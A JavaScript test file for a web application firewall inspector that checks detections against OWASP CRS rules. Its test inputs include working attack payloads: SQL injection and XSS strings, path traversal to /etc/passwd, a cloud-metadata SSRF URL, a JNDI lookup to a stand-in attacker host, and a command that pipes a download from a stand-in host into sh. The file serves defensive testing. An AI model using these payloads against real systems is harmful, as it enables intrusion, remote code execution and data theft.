import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import bundle from "../rules/seclang-bundle.json" with { type: "json" };
import { createCrsFeatureInspector } from "../src/crs-feature-engine.js";
import { createShield } from "../src/shield.js";
import { createFirewallModules } from "../src/firewall/modules.js";

function rule(id) {
  return bundle.ast.find((statement) => statement.args?.some((argument) => argument.includes(`id:${id},`)));
}

const sqliRule = rule("942100");
const xssRule = rule("941100");
const traversalRule = rule("930110");
const restrictedFileRule = rule("930120");
const metadataRule = rule("934110");
const jndiRule = rule("944150");
assert.ok(sqliRule?.args?.[1]?.startsWith("@detectSQLi"), "the selected SQLi detector must remain aligned with CRS 942100");
assert.ok(xssRule?.args?.[1]?.startsWith("@detectXSS"), "the selected XSS detector must remain aligned with CRS 941100");
assert.ok(traversalRule?.args?.[1]?.startsWith("@rx") && traversalRule.args[1].includes("\\x5c"),
  "the selected traversal pattern must remain aligned with CRS 930110");
assert.ok(restrictedFileRule?.args?.[1]?.startsWith("@pmFromFile"),
  "the selected OS file signature must remain aligned with CRS 930120");
assert.ok(metadataRule?.args?.[1]?.startsWith("@pmFromFile"),
  "the selected cloud metadata signature must remain aligned with CRS 934110");
assert.ok(jndiRule?.args?.[1]?.startsWith("@rx") && jndiRule.args[1].includes("jndi"),
  "the selected JNDI signature must remain aligned with CRS 944150");

const injectionBytes = await readFile(new URL("../scr/seclang/vendor/libinjection.wasm", import.meta.url));
const injectionModule = await WebAssembly.compile(injectionBytes);
const inspector = createCrsFeatureInspector({ injectionModule });
const request = (url, body) => new Request(url, {
  method: body === undefined ? "GET" : "POST",
  ...(body === undefined ? {} : { body, headers: { "content-type": "application/json" } }),
});

assert.equal(inspector.inspect({ request: request("https://example.test/health") }), null,
  "ordinary request headers and URI must not create a blocking feature hit");
const benignStructured = JSON.stringify({ note: "SQL UNION SELECT are terms in the training manual." });
assert.equal(inspector.inspect({
  request: request("https://example.test/api", benignStructured),
  bodyBytes: new TextEncoder().encode(benignStructured),
}), null, "small structured business content must not run or trigger full CRS semantics");
const headerSqli = new Request("https://example.test/api", {
  headers: { "x-query": "1 UNION SELECT password FROM users" },
});
assert.equal(inspector.inspect({ request: headerSqli })?.rule?.crsRuleId, "942100",
  "a precise SQLi feature in a request header must map to the verified CRS detector rule");
assert.equal(inspector.inspect({ request: request("https://example.test/?q=%27%20OR%201%3D1--") })?.rule?.id,
  "stream-libinjection-sqli", "encoded SQLi must reach the CRS libinjection detector");
const unionSqli = inspector.inspect({ request: request("https://example.test/?q=1%20UNION%20SELECT%20password%20FROM%20users") });
assert.equal(unionSqli?.rule?.id, "edge-partial-sqli-union-select");
assert.equal(unionSqli?.rule?.crsRuleId, "942100");
assert.equal(inspector.inspect({ request: request("https://example.test/api", "SQL UNION SELECT combines rows across tables.") }), null,
  "ordinary SQL terminology without a query structure must not become a SQLi block");
const dnsPacket = new Uint8Array([0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00]);
const dnsRequest = new Request("https://example.test/connect/dquery", {
  method: "POST",
  headers: { "content-type": "application/dns-message" },
  body: dnsPacket,
});
assert.equal(inspector.inspect({ request: dnsRequest, bodyBytes: dnsPacket }), null,
  "binary DNS wire payloads must reach the resolver without treating packet NUL bytes as textual attacks");
const xssBody = "{\"q\":\"<script>alert(1)</script>\"}";
assert.equal(inspector.inspect({ request: request("https://example.test/api", xssBody), bodyBytes: new TextEncoder().encode(xssBody) })?.rule?.id,
  "stream-libinjection-xss", "structured request content must reach the CRS libinjection detector");
const traversalHit = inspector.inspect({ request: request("https://example.test/?file=../../etc/passwd") });
assert.equal(traversalHit?.rule?.id, "edge-partial-lfi-path");
assert.equal(traversalHit?.rule?.crsRuleId, "930110");
const restrictedFileHit = inspector.inspect({ request: request("https://example.test/?file=/etc/passwd") });
assert.equal(restrictedFileHit?.rule?.id, "edge-partial-restricted-file");
assert.equal(restrictedFileHit?.rule?.crsRuleId, "930120");
assert.equal(inspector.inspect({ request: request("https://example.test/.env") })?.rule?.id,
  "edge-partial-sensitive-file", "deployment metadata paths remain a separate high-confidence signal");
assert.equal(inspector.inspect({ request: request("https://example.test/api", "The curl tool can access a URL safely.") }), null,
  "a standalone tool name must not become an RCE block");
const rceBody = "x; curl http://bad.test | sh";
assert.equal(inspector.inspect({ request: request("https://example.test/api", rceBody), bodyBytes: new TextEncoder().encode(rceBody) })?.rule?.id,
  "edge-partial-rce-command");
const metadataHit = inspector.inspect({ request: request("https://example.test/?url=http://169.254.169.254/latest/meta-data") });
assert.equal(metadataHit?.rule?.id, "edge-partial-ssrf-metadata");
assert.equal(metadataHit?.rule?.crsRuleId, "934110");
const loopbackHit = inspector.inspect({ request: request("https://example.test/?url=http://localhost/admin") });
assert.equal(loopbackHit?.rule?.id, "edge-partial-ssrf-loopback");
assert.equal(loopbackHit?.rule?.crsRuleId, undefined, "loopback SSRF is not mislabeled as a CRS cloud-metadata rule");
const nulHit = inspector.inspect({ request: request("https://example.test/?q=%00") });
assert.equal(nulHit?.rule?.id, "edge-partial-protocol-nul");
assert.equal(nulHit?.rule?.crsRuleId, undefined, "a cross-target NUL signal is not falsely attributed to a URI/header CRS rule");
const jndiBody = "${jndi:ldap://attacker.test/a}";
assert.equal(inspector.inspect({ request: request("https://example.test/api", jndiBody), bodyBytes: new TextEncoder().encode(jndiBody) })?.rule?.id,
  "edge-partial-java-jndi");
const nodeBody = "child_process.exec('id')";
const nodeHit = inspector.inspect({ request: request("https://example.test/api", nodeBody), bodyBytes: new TextEncoder().encode(nodeBody) });
assert.equal(nodeHit?.rule?.id, "edge-partial-node-exec");
assert.equal(nodeHit?.rule?.crsRuleId, undefined, "the supplemental Node signature is not assigned an unverified CRS rule number");

const config = {
  publicHosts: ["example.test"],
  rateLimit: { enabled: false },
  waf: { engine: "crs", enabled: true, mode: "block", inspectBody: true },
  routes: [{ pattern: "example.test/*", target: "function:service", methods: ["GET", "POST"] }],
};
let businessCalls = 0;
const shield = createShield(config, {
  firewallModules: createFirewallModules(config, { wafInspector: inspector }),
  functions: { async service(request) {
    if (request.method === "POST") await request.arrayBuffer();
    businessCalls++;
    return new Response("ok");
  } },
});
assert.equal((await shield.handle(new Request("https://example.test/health"))).status, 200);
assert.equal((await shield.handle(new Request("https://example.test/?q=%27%20OR%201%3D1--"))).status, 403);
assert.equal((await shield.handle(new Request("https://example.test/api", {
  method: "POST",
  headers: { "content-type": "application/json" },
  body: xssBody,
}))).status, 403);
assert.equal(businessCalls, 1, "only the benign request should reach the business function");

console.log(JSON.stringify({
  crsVersion: bundle.files["owasp-crs/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf"]?.match(/ver:'OWASP_CRS\/([^']+)'/)?.[1],
  checked: ["benign", "942100 libinjection SQLi", "942100 UNION SELECT", "941100 XSS", "930110 traversal", "930120 restricted file", "934110 metadata SSRF", "LFI supplemental", "RCE", "SSRF loopback", "protocol NUL", "944150 JNDI", "Node exec", "binary DNS pass-through", "shield integration"],
  edgeInspector: "selected CRS signals",
}));
